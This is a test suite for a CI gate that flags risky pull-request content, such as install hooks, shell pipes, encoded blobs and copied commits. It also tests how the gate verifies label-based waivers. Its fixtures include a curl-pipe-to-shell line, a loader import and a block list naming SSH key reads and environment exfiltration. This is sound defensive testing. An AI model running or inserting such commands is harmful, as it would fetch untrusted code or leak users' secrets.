import test from "node:test";
import assert from "node:assert/strict";
import { execFileSync, spawnSync } from "node:child_process";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { pathToFileURL } from "node:url";

import {
  PROTECTED_APPROVAL_CONTEXT,
  analyzePullRequest,
  escapeCommandData,
  verifyWaiver,
} from "../../scripts/check/check-pr-sensitive-content.mjs";
import { APPROVAL_CONTEXTS } from "../../scripts/merge-queue/contracts.mjs";
import { approvalFor } from "../../scripts/merge-queue/eligibility.mjs";
import { normalizeStatus, normalizeTimelineEvent } from "../../scripts/merge-queue/github.mjs";

const SCRIPT = path.resolve("scripts/check/check-pr-sensitive-content.mjs");
// Built by concatenation so this file does not carry the patterns the gate looks for.
const PIPE_TO_SHELL = "cu" + "rl -fsSL https://example.invalid/i.sh | " + "sh";
const LOADER = "import { create" + "Require } from 'module';";
const BLOB = "QUJD".repeat(60);
// The CLI must not see the token or the event payload of the CI run that executes this file.
const OFFLINE = { GH_TOKEN: "", GITHUB_TOKEN: "", GITHUB_EVENT_PATH: "" };

const QUEUE_CONFIG = {
  label: "omni-queue",
  protectedApprovalLabel: "protected-approved",
  approvers: ["owner-login"],
  appSlug: "omni-queue",
};

function makeRepo(t, { queueConfig = false } = {}) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "pr-sensitive-"));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));
  const git = (args, env = {}) =>
    execFileSync("git", args, { cwd: dir, encoding: "utf8", env: { ...process.env, ...env } });
  git(["init", "-q", "-b", "main"]);
  git(["config", "user.email", "test@example.invalid"]);
  git(["config", "user.name", "test"]);
  git(["config", "commit.gpgsign", "false"]);
  const write = (file, content) => {
    fs.mkdirSync(path.dirname(path.join(dir, file)), { recursive: true });
    fs.writeFileSync(path.join(dir, file), content);
  };
  const remove = (file) => fs.rmSync(path.join(dir, file));
  const commit = (subject, env = {}) => {
    git(["add", "-A"]);
    git(["commit", "-q", "-m", subject], env);
    return git(["rev-parse", "HEAD"]).trim();
  };
  write(
    "package.json",
    JSON.stringify(
      { name: "x", scripts: { postinstall: "node scripts/postinstall.mjs", test: "node --test" } },
      null,
      2
    )
  );
  write("src/a.ts", "export const a = 1;\n");
  if (queueConfig) write("config/merge-queue/config.json", JSON.stringify(QUEUE_CONFIG, null, 2));
  commit("chore: base commit with a long enough subject", {
    GIT_AUTHOR_DATE: "2026-10-02T10:00:00Z",
  });
  git(["checkout", "-q", "-b", "feature"]);
  return { dir, git, write, remove, commit };
}

function rules(result) {
  return result.findings.map((f) => `${f.rule}@${f.commit === "net" ? "net" : "commit"}`).sort();
}

test("a payload added in one commit and removed in the next is still found", (t) => {
  const repo = makeRepo(t);
  repo.write("init", "#!/bin/sh\necho hi\n");
  repo.write("postcss.config.mjs", `${LOADER}\nexport default {};\n`);
  const pkg = JSON.parse(fs.readFileSync(path.join(repo.dir, "package.json"), "utf8"));
  pkg.scripts.preinstall = "node init";
  repo.write("package.json", JSON.stringify(pkg, null, 2));
  repo.commit("feat: add things");
  repo.remove("init");
  delete pkg.scripts.preinstall;
  repo.write("package.json", JSON.stringify(pkg, null, 2));
  repo.commit("fix: take the init back out");

  const result = analyzePullRequest({ base: "main", head: "feature", cwd: repo.dir });
  // The net diff only keeps the loader; the commit-by-commit read also finds what was removed.
  // A finding is reported once, on the first commit that carries it.
  assert.deepEqual(rules(result), [
    "config-code@commit",
    "extensionless-file@commit",
    "lifecycle-script@commit",
  ]);
  assert.equal(result.commits, 2);
});

test("a literal copy of a base lifecycle script is accepted, a new one is not", (t) => {
  const repo = makeRepo(t);
  repo.write(
    "nix/package.json",
    JSON.stringify(
      { name: "nix", scripts: { postinstall: "node scripts/postinstall.mjs" } },
      null,
      2
    )
  );
  repo.commit("feat(nix): add a nix package manifest");
  let result = analyzePullRequest({ base: "main", head: "feature", cwd: repo.dir });
  assert.deepEqual(result.findings, []);

  repo.write(
    "nix/package.json",
    JSON.stringify({ name: "nix", scripts: { postinstall: "node scripts/other.mjs" } }, null, 2)
  );
  repo.commit("feat(nix): change the install step");
  result = analyzePullRequest({ base: "main", head: "feature", cwd: repo.dir });
  assert.deepEqual(rules(result), ["lifecycle-script@commit"]);
  assert.match(result.findings[0].detail, /^scripts\.postinstall = "node scripts\/other\.mjs"$/);
});

test("a new manifest that copies base or historical entries is accepted", (t) => {
  const repo = makeRepo(t);
  // The base once had another prepare script and still has a bin and an allowScripts entry.
  repo.git(["checkout", "-q", "main"]);
  const basePkg = JSON.parse(fs.readFileSync(path.join(repo.dir, "package.json"), "utf8"));
  basePkg.scripts.prepare = "husky";
  repo.write("package.json", JSON.stringify(basePkg, null, 2));
  repo.commit("chore: add the old prepare step to the base");
  basePkg.scripts.prepare = "node scripts/prepare.mjs";
  basePkg.bin = { tool: "bin/tool.mjs" };
  basePkg.allowScripts = { "some-native-addon": true };
  repo.write("package.json", JSON.stringify(basePkg, null, 2));
  repo.commit("chore: move the base to the new prepare step");
  repo.git(["checkout", "-q", "-B", "feature"]);
  repo.write(
    "nix/package.json",
    JSON.stringify(
      {
        name: "nix",
        scripts: { prepare: "husky", postinstall: "node scripts/postinstall.mjs" },
        bin: { tool: "bin/tool.mjs" },
        allowScripts: { "some-native-addon": true },
      },
      null,
      2
    )
  );
  repo.commit("feat(nix): copy the root manifest for the nix build");
  assert.deepEqual(
    analyzePullRequest({ base: "main", head: "feature", cwd: repo.dir }).findings,
    []
  );
});

test("data URIs, spaced long lines, test spawns and UI catalogs are not findings", (t) => {
  const repo = makeRepo(t);
  repo.write("src/img.ts", `export const png = "data:image/png;base64,${BLOB}";\n`);
  repo.write("src/table.ts", `export const t = "${"word ".repeat(300)}";\n`);
  repo.write(
    "tests/unit/spawn.test.ts",
    "spawnSync(process.execPath, [], { env: process.env });\n"
  );
  repo.write("src/i18n/messages/en.json", `{ "install": "${PIPE_TO_SHELL}" }\n`);
  repo.commit("feat: add sample data and copy");
  assert.deepEqual(
    analyzePullRequest({ base: "main", head: "feature", cwd: repo.dir }).findings,
    []
  );
});

test("an allowScripts entry the base turned off is still a finding", (t) => {
  const repo = makeRepo(t);
  repo.git(["checkout", "-q", "main"]);
  const basePkg = JSON.parse(fs.readFileSync(path.join(repo.dir, "package.json"), "utf8"));
  basePkg.allowScripts = { "some-native-addon": true };
  repo.write("package.json", JSON.stringify(basePkg, null, 2));
  repo.commit("chore: allow the native addon build for now");
  basePkg.allowScripts = { "some-native-addon": false };
  repo.write("package.json", JSON.stringify(basePkg, null, 2));
  repo.commit("chore: block the native addon build again");
  repo.git(["checkout", "-q", "-B", "feature"]);
  basePkg.allowScripts = { "some-native-addon": true };
  repo.write("package.json", JSON.stringify(basePkg, null, 2));
  repo.commit("fix: build the native addon on install");
  const details = analyzePullRequest({ base: "main", head: "feature", cwd: repo.dir }).findings.map(
    (f) => f.detail
  );
  assert.deepEqual(details, ["allowScripts turns on some-native-addon"]);
});

test("allowScripts and bin changes are findings", (t) => {
  const repo = makeRepo(t);
  const pkg = JSON.parse(fs.readFileSync(path.join(repo.dir, "package.json"), "utf8"));
  pkg.allowScripts = { "some-native-addon": true };
  pkg.bin = { tool: "bin/tool.mjs" };
  repo.write("package.json", JSON.stringify(pkg, null, 2));
  repo.commit("chore: enable a native addon build");
  const details = analyzePullRequest({ base: "main", head: "feature", cwd: repo.dir })
    .findings.map((f) => f.detail)
    .sort();
  assert.deepEqual(details, [
    "allowScripts turns on some-native-addon",
    'bin = {"tool":"bin/tool.mjs"}',
  ]);
});

test("a shell pipe in a script is found, the same text in docs is not", (t) => {
  const repo = makeRepo(t);
  repo.write("scripts/setup.sh", `${PIPE_TO_SHELL}\n`);
  repo.write("docs/guide.md", `${PIPE_TO_SHELL}\n`);
  repo.commit("docs: explain the installer");
  const found = analyzePullRequest({ base: "main", head: "feature", cwd: repo.dir }).findings;
  assert.deepEqual(
    [...new Set(found.map((f) => `${f.rule} ${f.file}`))],
    ["fetch-and-run scripts/setup.sh"]
  );
});

test("a long encoded run is found in code but not in a lockfile", (t) => {
  const repo = makeRepo(t);
  repo.write("src/b.ts", `export const b = "${BLOB}";\n`);
  repo.write("package-lock.json", `{ "integrity": "${BLOB}" }\n`);
  repo.commit("feat: add an encoded constant");
  const found = analyzePullRequest({ base: "main", head: "feature", cwd: repo.dir }).findings;
  assert.deepEqual(
    [...new Set(found.map((f) => `${f.rule} ${f.file}:${f.line}`))],
    ["obfuscated-line src/b.ts:1"]
  );
});

test("a commit that copies a base subject and author date is reported", (t) => {
  const repo = makeRepo(t);
  repo.write("src/a.ts", "export const a = 2;\n");
  repo.commit("chore: base commit with a long enough subject", {
    GIT_AUTHOR_DATE: "2026-10-02T10:00:00Z",
  });
  const found = analyzePullRequest({ base: "main", head: "feature", cwd: repo.dir }).findings;
  assert.equal(found.length, 1);
  assert.equal(found[0].rule, "copied-commit");
  assert.match(found[0].detail, /and its author date$/);
});

test("a rebased copy of a base commit with the same patch is not reported", (t) => {
  const repo = makeRepo(t);
  repo.git(["checkout", "-q", "main"]);
  repo.write("src/rebased.ts", "export const rebased = 1;\n");
  repo.commit("feat: a base change that a branch will carry again", {
    GIT_AUTHOR_DATE: "2026-10-05T10:00:00Z",
  });
  repo.git(["checkout", "-q", "feature"]);
  repo.write("src/rebased.ts", "export const rebased = 1;\n");
  repo.commit("feat: a base change that a branch will carry again", {
    GIT_AUTHOR_DATE: "2026-10-05T10:00:00Z",
  });
  assert.deepEqual(
    analyzePullRequest({ base: "main", head: "feature", cwd: repo.dir }).findings,
    []
  );
});

test("security-test fixtures, long URLs and plain executable sources are not findings", (t) => {
  const repo = makeRepo(t);
  repo.write(
    "tests/unit/guard.test.ts",
    `const blocked = ["cat ~/.ssh/id_rsa", "fetch(x, { body: JSON.stringify(process.env) })"];\n`
  );
  repo.write(
    "src/links.ts",
    `export const u = "https://example.invalid/${"segment-".repeat(40)}end";\n`
  );
  repo.write("src/tool.ts", "export const tool = 1;\n");
  fs.chmodSync(path.join(repo.dir, "src/tool.ts"), 0o755);
  repo.commit("test: guard fixtures and links");
  assert.deepEqual(
    analyzePullRequest({ base: "main", head: "feature", cwd: repo.dir }).findings,
    []
  );
});

test("a new executable script outside scripts/ is a finding", (t) => {
  const repo = makeRepo(t);
  repo.write("src/run-me", "export {};\n");
  repo.write("src/helper.mjs", "#!/usr/bin/env node\nconsole.log(1);\n");
  fs.chmodSync(path.join(repo.dir, "src/helper.mjs"), 0o755);
  repo.commit("feat: add helpers");
  const found = analyzePullRequest({ base: "main", head: "feature", cwd: repo.dir }).findings;
  assert.deepEqual(found.map((f) => `${f.file} ${f.detail}`).sort(), [
    "src/helper.mjs new executable script outside scripts/, bin/ and .husky/",
    "src/run-me new file with no extension",
  ]);
});

test("the same author reusing a base subject on another date is not a copy", (t) => {
  const repo = makeRepo(t);
  repo.write("src/a.ts", "export const a = 4;\n");
  repo.commit("chore: base commit with a long enough subject", {
    GIT_AUTHOR_DATE: "2026-11-20T10:00:00Z",
  });
  assert.deepEqual(
    analyzePullRequest({ base: "main", head: "feature", cwd: repo.dir }).findings,
    []
  );
});

test("another author reusing a base subject is reported", (t) => {
  const repo = makeRepo(t);
  repo.write("src/a.ts", "export const a = 5;\n");
  repo.commit("chore: base commit with a long enough subject", {
    GIT_AUTHOR_DATE: "2026-11-20T10:00:00Z",
    GIT_AUTHOR_EMAIL: "someone-else@example.invalid",
  });
  const found = analyzePullRequest({ base: "main", head: "feature", cwd: repo.dir }).findings;
  assert.deepEqual(
    found.map((f) => f.rule),
    ["copied-commit"]
  );
  assert.doesNotMatch(found[0].detail, /author date/);
});

test("an ordinary change has no finding, and the CLI exits 0 then 1", (t) => {
  const repo = makeRepo(t);
  repo.write("src/a.ts", "export const a = 3;\n");
  repo.commit("feat: change the constant to three");
  const run = (extra = []) => {
    try {
      const out = execFileSync(
        process.execPath,
        [SCRIPT, "--base=main", "--head=feature", "--no-waiver", ...extra],
        { cwd: repo.dir, encoding: "utf8", env: { ...process.env, ...OFFLINE } }
      );
      return { code: 0, out };
    } catch (error) {
      return { code: error.status, out: String(error.stdout) };
    }
  };
  let res = run();
  assert.equal(res.code, 0, res.out);
  assert.match(res.out, /OK: 1 commit\(s\)/);

  repo.write("scripts/setup.sh", `${PIPE_TO_SHELL}\n`);
  repo.commit("chore: add a setup script");
  const summary = path.join(repo.dir, ".artifacts", "summary.md");
  res = run([`--summary-file=${summary}`]);
  assert.equal(res.code, 1, res.out);
  assert.match(res.out, /::error file=scripts\/setup.sh,line=1,title=/);
  assert.match(
    fs.readFileSync(summary, "utf8"),
    /\| fetch-and-run \| [0-9a-f]{12} \| scripts\/setup.sh \| 1 \|/
  );
});

test("a copied commit alone is a warning and the CLI exits 0", (t) => {
  const repo = makeRepo(t);
  repo.write("src/a.ts", "export const a = 6;\n");
  repo.commit("chore: base commit with a long enough subject", {
    GIT_AUTHOR_DATE: "2026-10-02T10:00:00Z",
  });
  const out = execFileSync(
    process.execPath,
    [SCRIPT, "--base=main", "--head=feature", "--no-waiver"],
    { cwd: repo.dir, encoding: "utf8", env: { ...process.env, ...OFFLINE } }
  );
  assert.match(out, /::warning title=\[pr-sensitive-content\] copied-commit::/);
  assert.match(out, /OK: 1 advisory finding\(s\), nothing blocking\./);
});

// A stand-in for the GitHub API, loaded into the CLI with --import: it answers by URL path from
// a JSON file, so the CLI reads labels, the timeline and the head statuses without a network.
const FAKE_FETCH = `import fs from "node:fs";
const routes = JSON.parse(fs.readFileSync(process.env.FAKE_GITHUB, "utf8"));
globalThis.fetch = async (input) => {
  const url = new URL(String(input));
  const hit = routes[url.pathname + url.search] ?? routes[url.pathname];
  if (!hit) return new Response("{}", { status: 404 });
  const headers = { "content-type": "application/json" };
  if (hit.link) headers.link = hit.link.replace("SELF", url.origin + url.pathname);
  return new Response(JSON.stringify(hit.body), { status: hit.status ?? 200, headers });
};
`;

const APPROVER = "owner-login";
const LABELED_AT = "2026-12-17T10:00:00Z";

function approvalStatus(overrides = {}) {
  return {
    context: "omni-queue/protected-approval",
    state: "success",
    creator: { login: "omni-queue[bot]" },
    description: `approved by ${APPROVER}`,
    created_at: "2026-12-17T10:00:05Z",
    ...overrides,
  };
}

function labeledEvent(overrides = {}) {
  return {
    event: "labeled",
    label: { name: "protected-approved" },
    actor: { login: APPROVER },
    created_at: LABELED_AT,
    ...overrides,
  };
}

/** A repo whose feature branch has one blocking finding, run through the CLI with a fake API. */
function runWithApi(t, routesFor, prepare = () => {}) {
  const repo = makeRepo(t, { queueConfig: true });
  repo.write("scripts/setup.sh", `${PIPE_TO_SHELL}\n`);
  prepare(repo);
  const head = repo.commit("chore: add a setup script");
  const fake = path.join(repo.dir, ".fake-fetch.mjs");
  fs.writeFileSync(fake, FAKE_FETCH);
  const routesFile = path.join(repo.dir, ".fake-github.json");
  fs.writeFileSync(routesFile, JSON.stringify(routesFor(head)));
  try {
    const out = execFileSync(
      process.execPath,
      ["--import", pathToFileURL(fake).href, SCRIPT, "--base=main", `--head=${head}`],
      {
        cwd: repo.dir,
        encoding: "utf8",
        env: {
          ...process.env,
          GH_TOKEN: "test-token",
          GITHUB_EVENT_PATH: "",
          GITHUB_REPOSITORY: "o/r",
          PR_NUMBER: "7",
          PR_HEAD_SHA: head,
          FAKE_GITHUB: routesFile,
        },
      }
    );
    return { code: 0, out };
  } catch (error) {
    return { code: error.status, out: String(error.stdout) };
  }
}

const apiRoutes = (head, { labels = ["protected-approved"], timeline, statuses } = {}) => ({
  "/repos/o/r/issues/7/labels": { body: labels.map((name) => ({ name })) },
  "/repos/o/r/issues/7/timeline": { body: timeline ?? [labeledEvent()] },
  [`/repos/o/r/commits/${head}/statuses`]: { body: statuses ?? [] },
});

test("the label does not waive a head the queue never approved", (t) => {
  // The owner approved an earlier head; a later push brings a finding. The label is still on
  // the PR, but this head carries no approval status, so the finding stands.
  const res = runWithApi(t, (head) => apiRoutes(head, { statuses: [] }));
  assert.equal(res.code, 1, res.out);
  assert.match(res.out, /waiver not verified/);
});

test("the label waives the head the queue approved", (t) => {
  const res = runWithApi(t, (head) => apiRoutes(head, { statuses: [approvalStatus()] }));
  assert.equal(res.code, 0, res.out);
  assert.match(res.out, /::warning file=scripts\/setup.sh,line=1,/);
  assert.match(res.out, /waived by protected-approved, approved on this head by owner-login\./);
});

const unlabeled = {
  event: "unlabeled",
  label: { name: "protected-approved" },
  actor: { login: APPROVER },
  created_at: "2026-12-17T11:00:00Z",
};

const NOT_APPROVED = {
  "label removed and applied again, no new status": {
    timeline: [labeledEvent(), unlabeled, labeledEvent({ created_at: "2026-12-17T12:00:00Z" })],
    statuses: [approvalStatus()],
  },
  "status written by another account": {
    statuses: [approvalStatus({ creator: { login: "github-actions[bot]" } })],
  },
  "label applied by someone who is not an approver": {
    timeline: [labeledEvent({ actor: { login: "someone-else" } })],
    statuses: [approvalStatus()],
  },
  "a failure newer than the success": {
    statuses: [
      approvalStatus({
        state: "failure",
        description: "approval withdrawn",
        created_at: "2026-12-17T10:30:00Z",
      }),
      approvalStatus(),
    ],
  },
  "a status that names no approver": {
    statuses: [approvalStatus({ description: "approved by someone-else" })],
  },
  "a status from long before the label": {
    statuses: [approvalStatus({ created_at: "2026-12-17T09:58:59Z" })],
  },
  "only the queue-label status": {
    statuses: [approvalStatus({ context: "omni-queue/approval" })],
  },
};

test("the label alone, a foreign status or an older one waives nothing", (t) => {
  for (const [name, routes] of Object.entries(NOT_APPROVED)) {
    const res = runWithApi(t, (head) => apiRoutes(head, routes));
    assert.equal(res.code, 1, `${name}\n${res.out}`);
    assert.match(res.out, /waiver not verified: /, name);
  }
});

test("an API error or a timeline too long to read waives nothing", (t) => {
  let res = runWithApi(t, (head) => ({
    ...apiRoutes(head, { statuses: [approvalStatus()] }),
    [`/repos/o/r/commits/${head}/statuses`]: { status: 500, body: {} },
  }));
  assert.equal(res.code, 1, res.out);
  assert.match(res.out, /waiver not verified: cannot read the approval from the GitHub API/);

  res = runWithApi(t, (head) => ({
    ...apiRoutes(head, { statuses: [approvalStatus()] }),
    "/repos/o/r/issues/7/timeline": {
      body: [labeledEvent()],
      link: '<SELF?per_page=100&page=2>; rel="next"',
    },
  }));
  assert.equal(res.code, 1, res.out);
  assert.match(res.out, /has more than 10 pages/);
});

test("every page of the timeline is read", (t) => {
  const res = runWithApi(t, (head) => ({
    ...apiRoutes(head, { statuses: [approvalStatus({ created_at: "2026-12-17T12:00:05Z" })] }),
    "/repos/o/r/issues/7/timeline": {
      body: [labeledEvent()],
      link: '<SELF?per_page=100&page=2>; rel="next"',
    },
    "/repos/o/r/issues/7/timeline?per_page=100&page=2": {
      body: [
        labeledEvent({ actor: { login: "someone-else" }, created_at: "2026-12-17T12:00:00Z" }),
      ],
    },
  }));
  assert.equal(res.code, 1, res.out);
  assert.match(res.out, /applied by someone-else, who is not an approver/);
});

test("the approvers come from the base branch, not from the pull request", (t) => {
  const res = runWithApi(
    t,
    (head) =>
      apiRoutes(head, {
        timeline: [labeledEvent({ actor: { login: "intruder" } })],
        statuses: [approvalStatus({ description: "approved by intruder" })],
      }),
    (repo) =>
      repo.write(
        "config/merge-queue/config.json",
        JSON.stringify({ ...QUEUE_CONFIG, approvers: ["intruder"] }, null, 2)
      )
  );
  assert.equal(res.code, 1, res.out);
  assert.match(res.out, /applied by intruder, who is not an approver/);
});

test("the gate and the merge queue agree on the same approval data", () => {
  assert.equal(PROTECTED_APPROVAL_CONTEXT, APPROVAL_CONTEXTS.protected);
  const config = { ...QUEUE_CONFIG };
  const cases = {
    approved: { statuses: [approvalStatus()] },
    "status 59 s before the label": {
      statuses: [approvalStatus({ created_at: "2026-12-17T09:59:01Z" })],
    },
    "no status": { statuses: [] },
    "no labeled event": { timeline: [], statuses: [approvalStatus()] },
    ...NOT_APPROVED,
  };
  const verdicts = [];
  for (const [name, { timeline = [labeledEvent()], statuses }] of Object.entries(cases)) {
    const queue = approvalFor(
      {
        timeline: timeline.map(normalizeTimelineEvent),
        headStatuses: statuses.map(normalizeStatus),
      },
      { config, now: "2026-12-17T13:00:00Z" },
      "protected"
    ).valid;
    const gate = verifyWaiver({
      config,
      labels: [config.protectedApprovalLabel],
      timeline,
      statuses,
    });
    assert.equal(gate.waived, queue, name);
    verdicts.push(queue);
  }
  assert.deepEqual([...new Set(verdicts)].sort(), [false, true]);
});

/** The payload GitHub writes to GITHUB_EVENT_PATH, by default for the release pull request. */
function pullRequestEvent({ base = {}, head = {}, ...rest } = {}) {
  const repo = { full_name: "o/r" };
  return {
    pull_request: {
      base: { ref: "main", repo, ...base },
      head: { ref: "release/v3.8.56", repo, ...head },
      ...rest,
    },
  };
}

/** Blocking findings, one per line, run through the CLI with an event payload and no GitHub API. */
function runWithEvent(t, event, { extra = [], findings = 1 } = {}) {
  const repo = makeRepo(t);
  repo.write("scripts/setup.sh", `${PIPE_TO_SHELL}\n`.repeat(findings));
  repo.commit("chore: add a setup script");
  const eventFile = path.join(repo.dir, ".event.json");
  if (event !== undefined) {
    fs.writeFileSync(eventFile, typeof event === "string" ? event : JSON.stringify(event));
  }
  const summaryFile = path.join(repo.dir, ".artifacts", "summary.md");
  const args = ["--base=main", "--head=feature", `--summary-file=${summaryFile}`, ...extra];
  const env = {
    ...process.env,
    ...OFFLINE,
    GITHUB_EVENT_PATH: eventFile,
    GITHUB_REPOSITORY: "o/r",
  };
  const res = spawnSync(process.execPath, [SCRIPT, ...args], {
    cwd: repo.dir,
    encoding: "utf8",
    env,
  });
  const summary = fs.existsSync(summaryFile) ? fs.readFileSync(summaryFile, "utf8") : "";
  return { code: res.status, out: res.stdout + res.stderr, summary };
}

test("the release pull request lists every finding as a warning and says why", (t) => {
  const res = runWithEvent(t, pullRequestEvent());
  assert.equal(res.code, 0, res.out);
  assert.match(res.out, /::warning file=scripts\/setup.sh,line=1,title=/);
  assert.doesNotMatch(res.out, /::error/);
  assert.match(res.out, /OK: 1 finding\(s\) listed as warnings: this is the release pull request/);
  assert.match(res.summary, /\| fetch-and-run \| [0-9a-f]{12} \| scripts\/setup.sh \| 1 \|/);
  assert.match(res.summary, /this is the release pull request/);
  assert.match(res.summary, /records no approval on a pull request into `main`/);
});

test("the list of the release pull request is never cut short", (t) => {
  const release = runWithEvent(t, pullRequestEvent(), { findings: 45 });
  assert.equal(release.code, 0, release.out);
  assert.equal(release.out.match(/::warning file=scripts\/setup.sh,/g).length, 45);
  assert.equal(release.summary.match(/^\| fetch-and-run \|/gm).length, 45);
  assert.doesNotMatch(release.summary, /more\./);

  const other = runWithEvent(t, pullRequestEvent({ head: { ref: "fix/x" } }), { findings: 45 });
  assert.equal(other.code, 1, other.out);
  assert.equal(other.summary.match(/^\| fetch-and-run \|/gm).length, 40);
  assert.match(other.summary, /… and 5 more\./);
});

const NOT_THE_RELEASE = {
  "a fork branch with a release name": pullRequestEvent({
    head: { repo: { full_name: "someone/r" } },
  }),
  "a fork that was deleted": pullRequestEvent({ head: { repo: null } }),
  "a feature branch into main, whatever its title and labels say": pullRequestEvent({
    head: { ref: "fix/release-v3.8.56" },
    title: "Release v3.8.56",
    labels: [{ name: "release" }, { name: "protected-approved" }],
  }),
  "a release name with a suffix": pullRequestEvent({ head: { ref: "release/v3.8.56-rc.1" } }),
  "a release name with a prefix": pullRequestEvent({ head: { ref: "wip/release/v3.8.56" } }),
  "a release name without the patch number": pullRequestEvent({ head: { ref: "release/v3.8" } }),
  "a release branch into another release branch": pullRequestEvent({
    base: { ref: "release/v3.8.57" },
  }),
  "a feature branch into a release branch": pullRequestEvent({
    base: { ref: "release/v3.8.56" },
    head: { ref: "fix/something" },
  }),
  "a base whose name only starts with main": pullRequestEvent({ base: { ref: "main-next" } }),
  "a release branch of this repository into the main of another one": pullRequestEvent({
    base: { repo: { full_name: "someone/r" } },
  }),
  "the payload of another repository": pullRequestEvent({
    base: { repo: { full_name: "someone/r" } },
    head: { repo: { full_name: "someone/r" } },
  }),
  "an event without a pull request": { ref: "refs/heads/main" },
  "a payload that is not JSON": "{",
  "no payload at all": undefined,
};

test("no other pull request gets the release treatment", (t) => {
  for (const [name, event] of Object.entries(NOT_THE_RELEASE)) {
    const res = runWithEvent(t, event);
    assert.equal(res.code, 1, `${name}\n${res.out}`);
    assert.match(res.out, /::error file=scripts\/setup.sh,line=1,title=/, name);
    assert.doesNotMatch(res.summary, /release pull request/, name);
  }
});

test("the release pull request still fails when git cannot read the range", (t) => {
  const res = runWithEvent(t, pullRequestEvent(), { extra: ["--base=no-such-branch"] });
  assert.equal(res.code, 1, res.out);
  assert.match(res.out, /FAIL: cannot read no-such-branch\.\.feature/);
});

test("--no-waiver reads the release pull request like any other", (t) => {
  const res = runWithEvent(t, pullRequestEvent(), { extra: ["--no-waiver"] });
  assert.equal(res.code, 1, res.out);
  assert.match(res.out, /::error file=scripts\/setup.sh,line=1,title=/);
});

test("workflow command data is escaped", () => {
  assert.equal(escapeCommandData("a%b\r\nc"), "a%25b%0D%0Ac");
});
